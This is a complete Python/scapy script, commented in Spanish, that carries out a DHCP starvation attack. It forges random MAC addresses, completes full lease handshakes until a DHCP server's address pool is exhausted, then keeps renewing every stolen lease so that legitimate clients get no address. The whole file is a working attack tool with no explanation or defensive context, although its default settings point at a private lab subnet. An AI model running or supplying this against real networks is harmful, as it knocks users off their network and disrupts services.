#!/usr/bin/env python3
from scapy.all import *
import random, threading, time, argparse

p = argparse.ArgumentParser()
p.add_argument("-i", "--iface", default="eth0")
p.add_argument("-s", "--server", default="10.0.10.1")
p.add_argument("--pool-start", default="10.0.10.100")
p.add_argument("--pool-end", default="10.0.10.199")
p.add_argument("-o", "--ocupadas", type=int, default=3)
a = p.parse_args()

iface = a.iface
server_ip = a.server
server_mac = getmacbyip(server_ip)
pool_start = int(a.pool_start.split(".")[-1])
pool_end = int(a.pool_end.split(".")[-1])
capacidad = (pool_end - pool_start + 1) - a.ocupadas

leases = {}
lock = threading.Lock()
seguir = threading.Event()
seguir.set()

def random_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0,255) for _ in range(5))

def es_del_server(pkt, xid, tipo):
    return (pkt.haslayer(DHCP) and pkt[BOOTP].xid == xid
            and pkt[DHCP].options[0][1] == tipo
            and pkt.haslayer(IP) and pkt[IP].src == server_ip)

def enviar_y_esperar(pkt, xid, tipo, timeout=3):
    res = sniff(iface=iface, timeout=timeout, count=1,
                filter="udp and (port 67 or port 68)",
                lfilter=lambda p: es_del_server(p, xid, tipo),
                started_callback=lambda: sendp(pkt, iface=iface, verbose=False))
    return res[0] if res else None

def dora(mac):
    xid = random.randint(1, 0xffffffff)
    discover = (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")
                / IP(src="0.0.0.0", dst="255.255.255.255")
                / UDP(sport=68, dport=67)
                / BOOTP(chaddr=mac2str(mac), xid=xid, flags=0x8000)
                / DHCP(options=[("message-type","discover"),"end"]))
    offer = enviar_y_esperar(discover, xid, 2)
    if not offer:
        return None
    ip = offer[BOOTP].yiaddr
    request = (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")
               / IP(src="0.0.0.0", dst="255.255.255.255")
               / UDP(sport=68, dport=67)
               / BOOTP(chaddr=mac2str(mac), xid=xid, flags=0x8000)
               / DHCP(options=[("message-type","request"),
                                ("requested_addr", ip),
                                ("server_id", server_ip), "end"]))
    ack = enviar_y_esperar(request, xid, 5)
    return (ip, xid) if ack else None

def renovar(mac, ip, xid):
    request = (Ether(src=mac, dst=server_mac)
               / IP(src=ip, dst=server_ip)
               / UDP(sport=68, dport=67)
               / BOOTP(chaddr=mac2str(mac), ciaddr=ip, xid=xid)
               / DHCP(options=[("message-type","request"),("server_id",server_ip),"end"]))
    sendp(request, iface=iface, verbose=False)

def hilo_renovaciones():
    while seguir.is_set():
        time.sleep(40)
        with lock:
            for mac, d in list(leases.items()):
                renovar(mac, d["ip"], d["xid"])
        print(f"[~] Renovados {len(leases)}")

print(f"[*] Pool {pool_start}-{pool_end} | ocupadas {a.ocupadas} | a consumir {capacidad}")

fallos = 0
while len(leases) < capacidad and fallos < 10:
    mac = random_mac()
    r = dora(mac)
    if r:
        ip, xid = r
        with lock:
            leases[mac] = {"ip": ip, "xid": xid}
        fallos = 0
        print(f"[+] {ip} ({mac}) {len(leases)}/{capacidad}")
    else:
        fallos += 1
        print(f"[-] sin respuesta real ({fallos})")
    time.sleep(0.05)

print(f"[*] {'POOL AGOTADO' if len(leases)>=capacidad else 'cortado'} {len(leases)}/{capacidad}")
threading.Thread(target=hilo_renovaciones, daemon=True).start()
try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    seguir.clear()
